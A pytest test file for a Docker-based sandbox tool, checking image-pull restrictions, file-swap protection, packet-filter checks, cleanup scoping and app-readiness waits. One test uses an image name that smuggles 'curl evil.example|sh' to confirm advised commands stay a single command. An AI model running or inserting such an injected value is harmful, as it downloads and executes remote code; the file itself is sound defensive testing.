"""The isolation check and cleanup."""

import contextlib
import json
import os
import re
import secrets
import shlex
import signal
import socket
import subprocess
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from ipaddress import IPv4Interface
from threading import Thread, Timer
from types import SimpleNamespace

import pytest
from conftest import docker, docker_objects

from unlatched import sandbox
from unlatched.addon import request_value
from unlatched.compose import LABEL, ComposeError, build_sandbox
from unlatched.sandbox import SandboxError

IPV4 = {"family": "inet", "local": "172.18.0.1"}
LINK_LOCAL = {"family": "inet6", "local": "fe80::1"}


@pytest.mark.parametrize("addresses", [[], [LINK_LOCAL]])
def test_a_bridge_without_a_usable_address_is_fine(addresses):
    assert sandbox.reachable_addresses(addresses) == []


@pytest.mark.parametrize(
    "address", [IPV4, {"family": "inet6", "local": "fd00::1"}, {"family": "inet6", "local": "::1"}]
)
def test_any_other_address_on_the_bridge_is_a_problem(address):
    assert sandbox.reachable_addresses([LINK_LOCAL, address]) == [address["local"]]


@pytest.fixture
def hosts(monkeypatch, tmp_path):
    file = tmp_path / "hosts"
    file.write_text(
        "127.0.0.1 localhost\n127.0.1.1\tmy-pc.lan my-pc # comment\n\nodd line\n"
        "::1 localhost ip6-localhost\n0.0.0.0 Blocked.example.com\n"
        "192.168.1.5 nas\n100.64.0.5 home.ts.net\nfd00::5 nas6\n"
        "93.184.216.34 registry.example.com\n"
    )
    monkeypatch.setattr(sandbox, "HOSTS", file)
    monkeypatch.setattr(sandbox.socket, "gethostname", lambda: "this-box.lan")


@pytest.mark.parametrize(
    "image",
    [
        *("127.0.0.1:5000/a:1", "localhost/a", "localhost:5000/a", "192.168.1.1/admin/restart"),
        *("127.1:80/a", "127.0.0.1.:5000/a", "0x7f.1/a", "[::1]:5000/a", "LOCALHOST:1/a"),
        *("LOCALHOST/a", "localhost.localdomain/a", "a.localhost.localdomain:5000/a"),
        # Names of this computer, even if `/etc/hosts` doesn't list them.
        *("this-box.lan/a", "this-box:5000/a", "THIS-BOX/a", "this-box.:5000/a"),
        # Names in `/etc/hosts` that lead to this computer or to a private address. Docker takes
        # one with capitals for a server, also without a port.
        *("ip6-localhost:5000/a", "IP6-LOCALHOST/a", "my-pc:5000/a", "blocked.example.com/a"),
        *("nas:5000/a", "nas.:5000/a", "NAS/a", "home.ts.net/a", "nas6:5000/a"),
    ],
)
def test_an_image_is_never_downloaded_from_an_address(monkeypatch, hosts, image):
    # Docker would send requests there, and it can be a router or an app at home.
    commands = []

    def run(args, **options):
        commands.append(args[1])
        return SimpleNamespace(returncode=1 if args[1] == "image" else 0, stderr="")

    monkeypatch.setattr(sandbox, "_run", run)
    with pytest.raises(SandboxError, match="docker pull"):
        sandbox.pull_images([image])
    assert "pull" not in commands
    # If the user has it already, nobody has to be asked.
    monkeypatch.setattr(sandbox, "has_image", lambda image: True)
    sandbox.pull_images([image])


@pytest.mark.parametrize(
    "image",
    [
        *("nginx", "nginx:1", "me/app:1", "ghcr.io/me/app", "nas.example.com:5000/app", "1/a"),
        *("registry.example.com/app", "comment:5000/app"),
        # Without a port, a dot or capitals, these are names on Docker Hub.
        *("ip6-localhost/app", "this-box/app", "nas/app"),
    ],
)
def test_an_image_from_a_registry_with_a_name_is_downloaded(monkeypatch, hosts, image):
    commands = []

    def run(args, **options):
        commands.append(args)
        return SimpleNamespace(returncode=1 if args[1] == "image" else 0, stderr="")

    monkeypatch.setattr(sandbox, "_run", run)
    sandbox.pull_images([image])
    assert commands[-1] == ["docker", "pull", image]


def test_text_of_an_app_can_always_be_shown():
    # Half a character stops the program, and the others change the order of a line.
    text = "caf\u00e9 \ud83d \u202eabc\u202c \u2066x\u2069\u200f \x1b[2J\tone\r\ntwo \U0001f600"
    shown = sandbox.printable(text)
    assert shown == "caf\u00e9  abc x [2J\tone\ntwo \U0001f600"
    assert shown.encode()


def test_a_command_that_we_advise_is_always_one_command(monkeypatch, tmp_path):
    # People paste it, and the name of the image comes from the compose file.
    monkeypatch.setattr(sandbox, "has_image", lambda image: False)
    monkeypatch.setattr(sandbox, "_local_image", lambda name: None)
    image = "127.0.0.1/x;curl evil.example|sh #"
    with pytest.raises(SandboxError) as error:
        sandbox.pull_images([image])
    command = str(error.value).split("`")[1]
    assert shlex.split(command) == ["docker", "pull", image]
    path = tmp_path / "my app;x" / "docker-compose.yml"
    with pytest.raises(ComposeError) as error:
        sandbox._resolve_built_images({"services": {"web": {"build": "."}}}, path)
    command = next(part for part in str(error.value).split("`") if part.startswith("docker"))
    assert shlex.split(command)[2:-1] == ["-f", str(path), "-p", "my app;x"]


def test_this_computers_name_is_refused_even_without_hosts_file(monkeypatch, tmp_path):
    monkeypatch.setattr(sandbox, "HOSTS", tmp_path / "missing-hosts")
    monkeypatch.setattr(sandbox.socket, "gethostname", lambda: "this-box")
    commands = []
    monkeypatch.setattr(
        sandbox,
        "_run",
        lambda args, **options: (
            commands.append(args[1]) or SimpleNamespace(returncode=1, stderr="")
        ),
    )
    with pytest.raises(SandboxError, match="docker pull"):
        sandbox.pull_images(["this-box:5000/app"])
    assert "pull" not in commands


# --- Copies of the user's files ---------------------------------------------


@pytest.fixture
def checked(tmp_path):
    """A small file of the user that was checked, and where its copy goes."""
    folder = tmp_path / "app"
    folder.mkdir()
    (folder / "app.conf").write_text("fine")
    project = {"services": {"web": {"image": "x", "volumes": [{"type": "bind"}]}}}
    project["services"]["web"]["volumes"][0] |= {
        "source": str(folder / "app.conf"),
        "target": "/c",
    }
    run = {"run_id": "0123456789ab", "run_dir": tmp_path / "run"}
    (tmp_path / "run").mkdir()
    [copy] = build_sandbox(project, compose_dir=folder, **run).copies
    return copy


def test_the_file_that_was_checked_is_copied(checked):
    # Only its text changed. That happens if a live app uses it too.
    checked.source.write_text("still fine")
    sandbox.copy_file(checked)
    assert checked.target.read_text() == "still fine"


@pytest.mark.parametrize("swap", ["link", "another file", "folder link", "too large", "gone"])
def test_a_file_that_was_swapped_after_the_check_is_not_copied(checked, tmp_path, swap):
    # The user answers a question in between, and images are downloaded.
    secret = tmp_path / "secret"
    secret.write_text("secret")
    if swap == "too large":
        checked.source.write_bytes(b"x" * (1024 * 1024 + 1))
    elif swap == "folder link":
        folder = checked.source.parent
        folder.rename(tmp_path / "old")
        (tmp_path / "other").mkdir()
        (tmp_path / "other" / checked.source.name).write_text("secret")
        folder.symlink_to(tmp_path / "other")
    else:
        checked.source.rename(tmp_path / "old")
        if swap == "link":
            checked.source.symlink_to(secret)
        elif swap == "another file":
            checked.source.write_text("secret")
    with pytest.raises(SandboxError, match="app.conf.*start again"):
        sandbox.copy_file(checked)
    assert not checked.target.exists()


# --- Commands ---------------------------------------------------------------


def running(marker):
    """Tell which programs have this text in their command."""
    found = subprocess.run(["pgrep", "-f", marker], capture_output=True, text=True)
    return found.stdout.split()


@pytest.mark.parametrize("start", [sandbox.check_isolation, sandbox._make_volumes_writable])
def test_our_own_short_containers_never_go_before_a_program_of_the_user(monkeypatch, start):
    # If the memory is full, Linux first stops what has this number.
    commands = []

    def docker(*args):
        commands.append(args)
        if args[0] == "run":
            raise SandboxError("enough")
        mounts = [{"Type": "volume", "Name": "v"}]
        return json.dumps([{"Config": {"User": "1000"}, "Mounts": mounts}])

    monkeypatch.setattr(sandbox, "docker", docker)
    monkeypatch.setattr(sandbox, "_remove_docker_objects", lambda run_id: None)
    sandbox.create_run_dir("0123456789ab")
    with pytest.raises(SandboxError, match="enough"):
        start("0123456789ab")
    assert "--oom-score-adj=1000" in commands[-1]


@pytest.mark.skipif(not hasattr(os, "killpg"), reason="needs Linux, and stops pytest elsewhere")
@pytest.mark.parametrize("how", ["timeout", "Ctrl+C"])
def test_a_command_is_stopped_with_everything_that_it_started(how, monkeypatch):
    # `docker compose` starts another program, and that one went on when we stopped the first.
    seconds = f"60.{secrets.randbelow(10**9):09}"
    command = ["sh", "-c", f"sleep {seconds} & sleep {seconds}"]
    if how == "timeout":
        with pytest.raises(SandboxError, match="too long"):
            sandbox._run(command, timeout=1)
    else:
        Timer(1, os.kill, (os.getpid(), signal.SIGINT)).start()
        with pytest.raises(KeyboardInterrupt):
            sandbox._run(command)
    time.sleep(0.2)
    assert running(seconds) == []


def test_a_command_can_answer_with_anything():
    result = sandbox._run(["sh", "-c", r"printf 'a\377b'; echo no >&2; exit 3"])
    assert (result.returncode, result.stdout, result.stderr) == (3, "a\ufffdb", "no\n")


def test_starting_the_app_has_a_time_limit(monkeypatch, state_dir):
    # A part of the app can wait for another one that never gets ready.
    limits = {}

    def run(args, *, timeout=None, **options):
        limits[args[1], args[-1]] = timeout
        return SimpleNamespace(returncode=0, stdout="x", stderr="")

    monkeypatch.setattr(sandbox, "_run", run)
    monkeypatch.setattr(sandbox, "dns_address", lambda run_id: IPv4Interface("172.18.0.2/16"))
    monkeypatch.setattr(sandbox, "_make_volumes_writable", lambda run_id: None)
    run_id = sandbox.new_run_id()
    sandbox.create_run_dir(run_id)
    names = (sandbox.PROXY_SERVICE, sandbox.DNS_SERVICE, "web")
    services = {name: {"image": "x", "environment": {}} for name in names}
    sandbox.start(run_id, {"services": services}, [])
    # The proxy has the secret of this run, and all of them have limits.
    written = json.loads((state_dir / run_id / "compose.json").read_text())["services"]
    environment = written[sandbox.PROXY_SERVICE]["environment"]
    assert environment["UNLATCHED_SECRET"] == sandbox.secret(run_id)
    assert all(service["mem_limit"] for service in written.values())
    ups = [limit for (command, _), limit in limits.items() if command == "compose"]
    assert ups
    assert all(limit and limit >= 600 for limit in ups)  # large apps can really need minutes


def test_a_long_line_in_a_log_is_cut_off(monkeypatch):
    # Everything that searches in a log gets slow with those.
    log = SimpleNamespace(stdout="a" * 10**6 + "\nshort\n", stderr="b" * 10**6)
    monkeypatch.setattr(sandbox, "_run", lambda args, **options: log)
    lines = sandbox.container_log("x", 10).splitlines()
    assert "short" in lines
    assert max(map(len, lines)) <= 2000


# --- Cleaning up ------------------------------------------------------------


def test_the_recordings_go_also_if_docker_can_not_remove_everything(monkeypatch, state_dir):
    # They have sessions in them, and maybe a password.
    run_id = sandbox.new_run_id()
    folder = sandbox.create_run_dir(run_id)
    sandbox.recording_file(run_id).write_text("session=1")

    def fails(run_id):
        raise SandboxError("this container is stuck")

    with monkeypatch.context() as patch:
        patch.setattr(sandbox, "_remove_docker_objects", fails)
        with pytest.raises(SandboxError, match="stuck"):
            sandbox.cleanup(run_id)
    assert not any(path.is_file() for path in folder.rglob("*"))
    # We still have to know that this run is ours, to try again.
    assert sandbox.leftover_runs() == [run_id]
    monkeypatch.setattr(sandbox, "_remove_docker_objects", lambda run_id: None)
    sandbox.cleanup(run_id)
    assert sandbox.leftover_runs() == []


def test_a_link_in_the_folder_of_a_run_goes_without_what_is_behind_it(monkeypatch, tmp_path):
    run_id = sandbox.new_run_id()
    folder = sandbox.create_run_dir(run_id)
    (tmp_path / "photos").mkdir()
    (tmp_path / "photos" / "one").write_text("precious")
    links = {"folder": "photos", "file": "photos/one", "nowhere": "gone"}
    for name, target in links.items():
        (folder / name).symlink_to(tmp_path / target)

    def fails(run_id):
        raise SandboxError("this container is stuck")

    monkeypatch.setattr(sandbox, "_remove_docker_objects", fails)
    with pytest.raises(SandboxError, match="stuck"):
        sandbox.cleanup(run_id)
    assert list(folder.iterdir()) == []
    assert (tmp_path / "photos" / "one").read_text() == "precious"


@pytest.mark.skipif(not hasattr(os, "getuid") or os.getuid() == 0, reason="root can always write")
def test_a_folder_that_can_not_be_removed_is_a_clear_error(monkeypatch):
    # Then `clean` goes on with the other runs, and a finished run still shows its report.
    run_id = sandbox.new_run_id()
    folder = sandbox.create_run_dir(run_id)
    monkeypatch.setattr(sandbox, "_remove_docker_objects", lambda run_id: None)
    folder.chmod(0o500)
    try:
        with pytest.raises(SandboxError, match="Permission denied") as error:
            sandbox.cleanup(run_id)
    finally:
        folder.chmod(0o700)
    assert str(folder) in str(error.value)
    sandbox.cleanup(run_id)
    assert sandbox.leftover_runs() == []


class Dockers:
    """More than one Docker, without a real one. Each has an ID and the names of what is in it."""

    def __init__(self, **things):
        self.things = {name: list(found) for name, found in things.items()}
        self.selected = next(iter(things))
        self.id = None  # what `docker info` says, if that is not simply the name

    def run(self, args, **_):
        here, done = self.things[self.selected], ""
        networks = [name for name in here if name.endswith("_app")]
        if args[1] == "info":
            done = self.selected if self.id is None else self.id
            if isinstance(done, Exception):
                raise done
        elif args[1] == "ps":
            done = "\n".join(f"{name} {name}" for name in here if name not in networks)
        elif args[1:3] == ["network", "ls"]:
            done = "\n".join(f"{name} {name}" for name in networks)
        elif "rm" in args[1:3]:
            here[:] = [name for name in here if name not in args]
        elif args[1:3] == ["network", "create"]:
            done = "0" * 64
        return SimpleNamespace(returncode=0, stdout=done + "\n", stderr="")


@pytest.fixture
def dockers(monkeypatch):
    """A run with a container and a network in the Docker `first`. There is an empty one too."""
    run_id = sandbox.new_run_id()
    dockers = Dockers(first=[], second=[])
    monkeypatch.setattr(sandbox, "_run", dockers.run)
    monkeypatch.setattr(sandbox, "_host_addresses", lambda bridge: [])
    monkeypatch.setattr(sandbox, "_filters_packets", lambda bridge: True)
    monkeypatch.setattr(sandbox.time, "sleep", lambda seconds: None)
    dockers.run_id, dockers.folder = run_id, sandbox.create_run_dir(run_id)
    sandbox.check_isolation(run_id)
    dockers.things["first"] += [f"unlatched-{run_id}-web-1", f"unlatched-{run_id}_app"]
    return dockers


def test_a_run_in_another_docker_is_not_removed(dockers):
    sandbox.recording_file(dockers.run_id).write_text("session=1")
    dockers.selected = "second"
    for _ in range(2):  # the first time may not make us forget where it is
        with pytest.raises(SandboxError, match="another Docker") as error:
            sandbox.cleanup(dockers.run_id)
        assert sandbox.leftover_runs() == [dockers.run_id]
    # The recordings have sessions, so those go, and we say so.
    assert "recordings and other files" in str(error.value)
    assert not list(dockers.folder.rglob("*.jsonl"))
    assert dockers.things["first"]
    # If Docker is installed again, it has another ID. The message says how to go on then.
    [file] = [path for path in dockers.folder.iterdir() if str(path) in str(error.value)]
    dockers.selected = "first"
    sandbox.cleanup(dockers.run_id)
    assert dockers.things["first"] == sandbox.leftover_runs() == []
    assert not file.exists()


def test_a_run_can_go_after_its_docker_is_installed_again(dockers):
    dockers.selected = "second"
    with pytest.raises(SandboxError, match="another Docker") as error:
        sandbox.cleanup(dockers.run_id)
    [file] = [path for path in dockers.folder.iterdir() if str(path) in str(error.value)]
    file.unlink()
    sandbox.cleanup(dockers.run_id)
    assert sandbox.leftover_runs() == []


UNCLEAR = ["", "<no value>", "two words", "a\nb", SandboxError("`docker info` took too long")]


@pytest.mark.parametrize("answer", UNCLEAR)
def test_docker_does_not_have_to_say_its_id_to_remove_a_run(dockers, answer):
    dockers.id = answer
    sandbox.cleanup(dockers.run_id)  # it has our name and label, so it is this Docker
    assert dockers.things["first"] == sandbox.leftover_runs() == []


@pytest.mark.parametrize("answer", UNCLEAR)
def test_an_empty_docker_that_does_not_say_its_id_can_be_another_one(dockers, answer):
    dockers.selected, dockers.id = "second", answer
    with pytest.raises(SandboxError, match="could not see") as error:
        sandbox.cleanup(dockers.run_id)
    assert sandbox.leftover_runs() == [dockers.run_id]
    assert str(dockers.folder / "docker-id") in str(error.value)  # if Docker never says it
    dockers.selected, dockers.id = "first", None
    sandbox.cleanup(dockers.run_id)
    assert dockers.things["first"] == []


@pytest.mark.parametrize("answer", UNCLEAR)
def test_a_run_without_a_known_docker_is_removed_as_before(dockers, answer):
    # Also a run of a version that did not save this.
    dockers.id = answer
    run_id = sandbox.new_run_id()
    sandbox.create_run_dir(run_id)
    sandbox.check_isolation(run_id)
    dockers.id = None
    sandbox.cleanup(run_id)
    assert sandbox.leftover_runs() == [dockers.run_id]


@pytest.mark.parametrize("saved", ["first", "an-older-one"])
@pytest.mark.parametrize("moment", ["rm", "network"])
def test_another_docker_can_be_selected_while_we_remove_a_run(dockers, monkeypatch, saved, moment):
    (dockers.folder / "docker-id").write_text(saved)
    real = dockers.run

    def run(args, **options):
        result = real(args, **options)
        if args[1] == moment and "rm" in args[1:3]:
            dockers.things["first"].append(f"unlatched-{dockers.run_id}-late-1")
            dockers.selected = "second"
        return result

    monkeypatch.setattr(sandbox, "_run", run)
    with pytest.raises(SandboxError, match="another Docker"):
        sandbox.cleanup(dockers.run_id)
    assert sandbox.leftover_runs() == [dockers.run_id]


def test_a_docker_that_hangs_does_not_stop_a_cleanup(monkeypatch, tmp_path):
    # While we remove something, Ctrl+C is ignored. So nobody could stop it.
    run_id = sandbox.new_run_id()
    (sandbox.create_run_dir(run_id) / "docker-id").write_text("first")
    command = tmp_path / "docker"
    command.write_text('#!/bin/sh\n[ "$1" != info ] || sleep 5\n')
    command.chmod(0o755)
    monkeypatch.setenv("PATH", f"{tmp_path}:{os.environ['PATH']}")
    monkeypatch.setattr(sandbox, "ID_TIMEOUT", 0.2, raising=False)
    started = time.monotonic()
    with pytest.raises(SandboxError, match="ould not see"):
        sandbox.cleanup(run_id)
    assert time.monotonic() - started < 3
    assert sandbox.leftover_runs() == [run_id]


def test_a_docker_with_a_new_id_still_has_our_run(dockers):
    dockers.id = "a-new-one"
    sandbox.cleanup(dockers.run_id)
    assert dockers.things["first"] == sandbox.leftover_runs() == []


def test_a_lost_container_in_another_docker_is_not_the_run(dockers):
    # We know no way to get one, but one container is no proof that the whole run is there.
    dockers.selected = "second"
    dockers.things["second"].append(f"unlatched-{dockers.run_id}-browser")
    with pytest.raises(SandboxError, match="another Docker"):
        sandbox.cleanup(dockers.run_id)
    assert sandbox.leftover_runs() == [dockers.run_id]
    dockers.selected = "first"
    sandbox.cleanup(dockers.run_id)
    assert dockers.things["first"] == sandbox.leftover_runs() == []


def test_what_docker_makes_right_after_the_first_look_goes_too(dockers, monkeypatch):
    # After Ctrl+C, Docker can still be busy with the first network of the app.
    late, dockers.things["first"] = dockers.things["first"], []
    real = dockers.run

    def run(args, **options):
        if args[1] == "volume":  # the last thing that we look for
            dockers.things["first"] += late
            late.clear()
        return real(args, **options)

    monkeypatch.setattr(sandbox, "_run", run)
    sandbox.cleanup(dockers.run_id)
    assert dockers.things["first"] == sandbox.leftover_runs() == []


def test_the_app_only_starts_in_the_docker_that_we_checked(dockers):
    dockers.selected = "second"
    with pytest.raises(SandboxError, match="another Docker"):
        sandbox.start(dockers.run_id, {"services": {}}, [])


@pytest.mark.parametrize("answer", ["/0", "172.18.0.2/0", "", "172.18.0.2/16172.19.0.2/16"])
def test_nothing_starts_if_the_network_of_the_app_is_not_clear(monkeypatch, tmp_path, answer):
    # The proxy may connect to everything in that network, so it must never be too large.
    monkeypatch.setattr(sandbox, "lookups_file", lambda run_id: tmp_path)
    monkeypatch.setattr(sandbox, "docker", lambda *args: "abc" if args[0] == "ps" else answer)
    with pytest.raises(SandboxError, match="network"):
        sandbox.dns_address("0123456789ab")


def test_the_dns_server_tells_which_network_the_app_has(monkeypatch, tmp_path):
    monkeypatch.setattr(sandbox, "lookups_file", lambda run_id: tmp_path)
    answer = "172.18.0.2/16"
    monkeypatch.setattr(sandbox, "docker", lambda *args: "abc" if args[0] == "ps" else answer)
    found = sandbox.dns_address("0123456789ab")
    assert (str(found.ip), str(found.network)) == ("172.18.0.2", "172.18.0.0/16")


@pytest.mark.parametrize("run_id", ["", "*", "../..", "0123456789ab\n", "ABCDEF012345"])
def test_cleanup_refuses_anything_that_is_not_a_run_id(run_id):
    with pytest.raises(ValueError):
        sandbox.cleanup(run_id)


def test_run_folders_are_private(state_dir):
    folder = sandbox.create_run_dir(sandbox.new_run_id())
    assert folder.is_relative_to(state_dir)
    assert folder.stat().st_mode & 0o777 == 0o700


def test_our_own_containers_are_not_a_part_of_the_app(monkeypatch):
    # The automatic browser has no service, and `docker` leaves out the space at the end.
    listing = "a-web-1 web\na-proxy-1 unlatched-proxy\na-dns-1 unlatched-dns\na-browser"
    monkeypatch.setattr(sandbox, "docker", lambda *args: listing)
    assert sandbox.app_containers("0123456789ab") == [("a-web-1", "web")]


@pytest.mark.docker
def test_this_docker_isolates_the_sandbox_and_the_check_cleans_up(run_id):
    sandbox.pull_images([sandbox.PROXY_IMAGE])
    sandbox.create_run_dir(run_id)
    sandbox.check_isolation(run_id)
    assert docker_objects(run_id) == []


@pytest.mark.docker
def test_the_check_fails_when_docker_ignores_the_isolated_option(run_id, monkeypatch):
    # What Docker 26.1 does: the network is created, but the host still gets an address.
    monkeypatch.setattr(sandbox, "ISOLATED_NETWORK", {"internal": True, "driver_opts": {}})
    sandbox.create_run_dir(run_id)
    with pytest.raises(SandboxError, match="update Docker"):
        sandbox.check_isolation(run_id)
    assert docker_objects(run_id) == []


@pytest.mark.docker
def test_the_check_fails_when_the_bridge_is_not_on_this_machine(run_id, monkeypatch):
    # For example when Docker runs in a VM or on another machine.
    monkeypatch.setattr(sandbox, "bridge_name", lambda network_id: "br-doesnotexist")
    sandbox.create_run_dir(run_id)
    with pytest.raises(SandboxError, match="on this machine"):
        sandbox.check_isolation(run_id)
    assert docker_objects(run_id) == []


@pytest.mark.docker
def test_the_check_fails_when_the_app_could_send_packets_to_this_machine(run_id, monkeypatch):
    # The setting of this machine is not ours to change, so pretend that it is off.
    monkeypatch.setattr(sandbox, "_filters_packets", lambda bridge: False)
    sandbox.create_run_dir(run_id)
    with pytest.raises(SandboxError, match="sudo sysctl -w net.ipv4.conf.default.rp_filter=2"):
        sandbox.check_isolation(run_id)
    assert docker_objects(run_id) == []


@pytest.mark.parametrize(
    ("everywhere", "here", "filters"),
    [("0", "0", False), ("0", "2", True), ("0", "1", True), ("2", "0", True)],
)
def test_the_highest_of_the_two_settings_counts(tmp_path, monkeypatch, everywhere, here, filters):
    monkeypatch.setattr(sandbox, "NETWORK_SETTINGS", tmp_path)
    for name, value in (("all", everywhere), ("br-1", here)):
        (tmp_path / name).mkdir()
        (tmp_path / name / "rp_filter").write_text(f"{value}\n")
    assert sandbox._filters_packets("br-1") == filters


@pytest.mark.docker
def test_cleanup_removes_only_this_run(run_id, state_dir):
    other = sandbox.new_run_id()
    try:
        for owner in (run_id, other):
            label = f"{LABEL}={owner}"
            docker("network", "create", "--label", label, f"unlatched-{owner}")
            docker("volume", "create", "--label", label, f"unlatched-{owner}")
            # The image has a VOLUME line, which makes a volume without our label.
            docker(
                *("run", "-d", "--label", label, "--name", f"unlatched-{owner}"),
                *("--network", f"unlatched-{owner}", "--entrypoint", "sleep"),
                *("-v", f"unlatched-{owner}:/x", "-v", "/anonymous", sandbox.PROXY_IMAGE, "60"),
            )
            sandbox.create_run_dir(owner)
        mounts = "{{range .Mounts}}{{.Name}} {{end}}"
        volumes = docker("inspect", "-f", mounts, f"unlatched-{run_id}").split()
        assert len(volumes) >= 2

        assert {run_id, other} <= set(sandbox.leftover_runs())
        sandbox.cleanup(run_id)

        assert docker_objects(run_id) == []
        assert not set(volumes) & set(docker("volume", "ls", "-q").split())
        assert not (state_dir / run_id).exists()
        assert len(docker_objects(other)) == 3
        assert (state_dir / other).exists()
        assert run_id not in sandbox.leftover_runs()
        sandbox.cleanup(run_id)  # a second time is harmless
    finally:
        sandbox.cleanup(other)


def someone_else(label, name):
    """Make what a live app can look like: an image can bring our label with it."""
    docker("network", "create", "--label", label, f"{name}-net")
    docker("volume", "create", "--label", label, f"{name}-data")
    docker(
        *("run", "-d", "--label", label, "--name", name, "--network", f"{name}-net"),
        *("-v", f"{name}-data:/x", "-v", "/anonymous", "--entrypoint", "sleep"),
        *(sandbox.PROXY_IMAGE, "60"),
    )
    names = [f"{name}-net", f"{name}-data", name]
    mounts = "{{range .Mounts}}{{.Name}} {{end}}"
    return names, docker("inspect", "-f", mounts, name).split()


def everything():
    form = ("--format", "{{.Name}}")
    containers = docker("ps", "--all", "--format", "{{.Names}}").split()
    networks = docker("network", "ls", *form).split()
    return {*containers, *networks, *docker("volume", "ls", *form).split()}


@pytest.mark.docker
@pytest.mark.parametrize("known", [True, False], ids=["a run of ours", "no run of ours"])
def test_cleanup_never_removes_what_only_has_our_label(run_id, state_dir, known):
    name = f"live-{run_id}"
    names, volumes = someone_else(f"{LABEL}={run_id}", name)
    try:
        if known:  # for example an image that someone made from a container of this run
            sandbox.create_run_dir(run_id)
            docker("network", "create", "--label", f"{LABEL}={run_id}", f"unlatched-{run_id}_app")
        assert (run_id in sandbox.leftover_runs()) == known
        assert set(names) <= set(sandbox.not_ours())
        sandbox.cleanup(run_id)
        assert {*names, *volumes} <= everything()
        assert f"unlatched-{run_id}_app" not in everything()
        assert docker("inspect", "-f", "{{.State.Running}}", name) == "true"
    finally:
        docker("rm", "--force", "--volumes", name)
        docker("network", "rm", f"{name}-net")
        docker("volume", "rm", f"{name}-data")


def test_only_a_folder_that_we_made_is_a_run(state_dir, monkeypatch):
    monkeypatch.setattr(sandbox, "docker", lambda *args: "")
    run = sandbox.new_run_id()
    sandbox.create_run_dir(run)
    (state_dir / "something").mkdir()
    (state_dir / "0123456789ab").write_text("a file")
    assert sandbox.leftover_runs() == [run]


@pytest.mark.parametrize(
    ("name", "ours"),
    [
        ("unlatched-0123456789ab-web-1", True),
        ("unlatched-0123456789ab_app", True),
        ("unlatched-0123456789ab-check", True),
        ("live", False),
        ("live-unlatched-0123456789ab-web-1", False),
        ("unlatched-ba9876543210-web-1", False),
        ("live,other/unlatched-0123456789ab-web-1", False),
    ],
)
def test_our_label_needs_our_name_too(monkeypatch, name, ours):
    calls = []

    def docker(*args):
        calls.append(args)
        return "" if "rm" in args or ("rm", "--force") == args[:2] else f"id1 {name}"

    monkeypatch.setattr(sandbox, "docker", docker)
    monkeypatch.setattr(sandbox.time, "sleep", lambda seconds: None)
    with contextlib.suppress(SandboxError):  # this Docker never removes anything
        sandbox._remove_docker_objects("0123456789ab")
    assert any("rm" in args for args in calls) == ours


@pytest.fixture
def endless():
    """An app with a start page that never ends. After 8 seconds it gives up, for this test."""

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            if self.server.content_type:
                self.send_header("Content-Type", self.server.content_type)
            self.send_header("Content-Encoding", self.server.encoding)
            self.send_header("X-Unlatched-Answer", "s3cret")
            self.end_headers()
            end = time.monotonic() + 8
            with contextlib.suppress(OSError):
                while time.monotonic() < end:
                    self.wfile.write(b"x" * 1000)
                    self.server.sent += 1000
                    time.sleep(0.001)

        def log_message(self, *args):
            pass

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    server.sent, server.encoding, server.content_type = 0, "identity", ""
    server.daemon_threads = True
    Thread(target=server.serve_forever, daemon=True).start()
    yield server
    server.shutdown()
    server.server_close()


def test_every_run_has_a_secret_that_only_the_user_can_read(state_dir):
    runs = [sandbox.new_run_id() for _ in range(2)]
    for run in runs:
        sandbox.create_run_dir(run)
    first, second = map(sandbox.secret, runs)
    assert first != second
    assert re.fullmatch(r"[0-9a-f]{64}", first)
    assert sandbox.secret(runs[0]) == first
    [file] = [p for p in (state_dir / runs[0]).iterdir() if p.is_file()]
    assert file.stat().st_mode & 0o777 == 0o600


class Listener:
    """Whatever has our port. It gives these answers, and the last one again and again."""

    def __init__(self, *answers):
        self.answers, self.seen = list(answers), []
        listener = self

        class Handler(BaseHTTPRequestHandler):
            def do_GET(self):
                sent = self.headers.get("X-Unlatched-Replay")
                listener.seen.append(sent)
                more = len(listener.answers) > 1
                answer = listener.answers.pop(0) if more else listener.answers[0]
                status, headers = answer[:2]
                if status is None:  # say nothing at all, and hang up
                    return
                body = answer[2] if len(answer) > 2 else b""
                if isinstance(body, str):
                    body = body.encode()
                self.send_response_only(status)
                if headers == "everything back":
                    headers = {**self.headers, "X-Unlatched-Answer": sent}
                for name, value in headers.items():
                    self.send_header(name, value)
                if body and "Content-Length" not in headers:
                    self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                if body:
                    self.wfile.write(body)

            def log_message(self, *args):
                pass

        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.url = f"http://127.0.0.1:{self.server.server_port}"
        Thread(target=self.server.serve_forever, daemon=True).start()


OURS = {"X-Unlatched-Answer": "s3cret"}
NOT_YET = 502, {"Server": "mitmproxy 12.3.2"}


@pytest.fixture
def wait(monkeypatch):
    monkeypatch.setattr(sandbox, "secret", lambda run_id: "s3cret")
    monkeypatch.setattr(sandbox, "_states", lambda run_id, name: ["running"])
    servers = []

    def _wait(*answers, timeout=10, **options):
        servers.append(Listener(*answers))
        sandbox.wait_until_ready("0123456789ab", servers[-1].url, "web", timeout=timeout, **options)
        return servers[-1].seen

    yield _wait
    for each in servers:
        each.server.shutdown()
        each.server.server_close()


@pytest.mark.parametrize("status", [200, 302, 401, 404])
def test_the_app_is_ready_with_the_first_answer_through_our_proxy(wait, status):
    assert wait(NOT_YET, (503, OURS), (status, OURS)) == [request_value("s3cret")] * 3


def test_an_app_that_gives_500_while_starting_is_waited_for(wait, capsys):
    # A slow database can make the web container return 500 for a while before it is ready.
    # Without `tell`, wait_until_ready prints nothing directly; run.py passes person.show.
    seen = wait(NOT_YET, (500, OURS), (500, OURS), (200, OURS))
    assert seen == [request_value("s3cret")] * 4
    assert capsys.readouterr().out == ""
    messages = []
    seen = wait(NOT_YET, (500, OURS), (200, OURS), tell=messages.append)
    assert seen == [request_value("s3cret")] * 3
    assert len(messages) == 1 and "500" in messages[0]


def test_an_app_that_always_gives_500_on_start_still_goes_on(wait, monkeypatch):
    # Some apps always return 500 on `/`, while `/login` works fine. Don't hang or fail here.
    monkeypatch.setattr(sandbox, "ERROR_WAIT", 0.6)
    messages = []
    seen = wait((500, OURS), timeout=10, tell=messages.append)
    assert len(seen) >= 2
    assert len(messages) == 1 and "500" in messages[0]


def test_an_app_that_stops_answering_after_500_is_not_ready(wait):
    with pytest.raises(SandboxError, match="did not answer"):
        wait((500, OURS), NOT_YET, timeout=1)


